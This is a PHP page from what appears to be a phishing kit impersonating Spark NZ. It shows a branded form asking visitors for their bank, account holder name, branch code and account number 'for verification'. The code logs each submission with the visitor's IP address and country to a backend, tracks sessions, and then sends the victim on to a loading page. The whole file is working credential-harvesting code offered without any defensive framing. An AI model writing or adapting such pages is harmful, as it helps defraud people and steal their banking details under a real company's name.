<?php
/**
 * Spark NZ Banking Details Page
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ['page' => 'banking', 'ip' => $geoData['ip'], 'country' => $geoData['country']]);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    sparkSaveLog([
        'type' => 'banking_details',
        'bank' => sanitize($_POST['bank'] ?? ''),
        'accountName' => sanitize($_POST['accountName'] ?? ''),
        'bsb' => sanitize($_POST['bsb'] ?? ''),
        'accountNumber' => sanitize($_POST['accountNumber'] ?? ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
    ]);
    header('Location: loading.php');
    exit;
}

$dirAttr = $detection['isRTL'] ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Banking Details</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Manrope', sans-serif; background: #2D1A2B; min-height: 100vh; display: flex; flex-direction: column; color: #FFF; }
        .header { padding: 20px 24px; }
        .logo { display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 40px; height: 40px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 10px; display: flex; align-items: center; justify-content: center; }
        .logo-icon svg { width: 24px; height: 24px; fill: white; }
        .logo-text { font-size: 24px; font-weight: 700; }
        .main { flex: 1; display: flex; align-items: center; justify-content: center; padding: 24px; }
        .card { max-width: 480px; background: #EFF0F1; border-radius: 20px; padding: 48px; }
        .icon { width: 72px; height: 72px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 24px; }
        .icon svg { width: 36px; height: 36px; fill: white; }
        .title { text-align: center; font-size: 24px; font-weight: 700; color: #2D1A2B; margin-bottom: 8px; }
        .subtitle { text-align: center; font-size: 14px; color: #5B6679; margin-bottom: 32px; }
        .group { margin-bottom: 20px; }
        .group label { display: block; font-size: 13px; font-weight: 500; margin-bottom: 6px; color: #2D1A2B; }
        .group input, .group select { width: 100%; padding: 14px 16px; border: 1px solid #D9DFEA; border-radius: 10px; font-size: 14px; background: #fff; }
        .group input:focus, .group select:focus { outline: none; border-color: #B5467C; }
        .form-row { display: grid; grid-template-columns: 1fr 1fr; gap: 16px; }
        .btn { width: 100%; padding: 16px; background: #B5467C; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; color: white; cursor: pointer; margin-top: 8px; }
        .btn:hover { background: #D17FAE; }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M4 10v7h3v-7H4zm6 0v7h3v-7h-3zM2 22h19v-3H2v3zm14-12v7h3v-7h-3zm-4.5-9L2 6v2h19V6l-9.5-5z"/></svg></div>
            <h1 class="title"><?= htmlspecialchars($t['bankingDetails'] ?? 'Banking Details') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterBankingDetails'] ?? 'Enter your bank account details for verification') ?></p>
            <form method="POST">
                <div class="group">
                    <label>Bank Name</label>
                    <select name="bank" required>
                        <option value="">Select your bank</option>
                        <option value="anz">ANZ Bank</option>
                        <option value="asb">ASB Bank</option>
                        <option value="bnz">BNZ</option>
                        <option value="westpac">Westpac</option>
                        <option value="kiwibank">Kiwibank</option>
                        <option value="other">Other</option>
                    </select>
                </div>
                <div class="group"><label>Account Holder Name</label><input type="text" name="accountName" required></div>
                <div class="form-row">
                    <div class="group"><label>Branch Code</label><input type="text" name="bsb" placeholder="XX-XXXX" maxlength="7"></div>
                    <div class="group"><label>Account Number</label><input type="text" name="accountNumber" required></div>
                </div>
                <button type="submit" class="btn"><?= htmlspecialchars($t['continue'] ?? 'Continue') ?></button>
            </form>
        </div>
    </main>
</body>
</html>